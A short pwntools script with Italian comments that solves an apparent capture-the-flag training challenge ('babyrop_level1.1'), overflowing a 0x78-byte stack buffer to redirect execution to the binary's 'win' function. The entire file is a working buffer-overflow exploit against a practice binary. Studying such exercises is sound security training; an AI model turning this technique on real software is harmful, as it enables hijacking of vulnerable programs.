from pwn import * 
context.arch='amd64' #importante per ropchain
elf = ELF("/challenge/babyrop_level1.1")

io = elf.process() 

buff_addr = 0x78 #sec param read ghidra

#finto rop -> BO con addr win trovato con elf.symbols
#ricorda addr in p64
PAYLOAD = b"A"*buff_addr + p64(elf.symbols['win'])

io.sendline(PAYLOAD) #solo pl non size
io.interactive()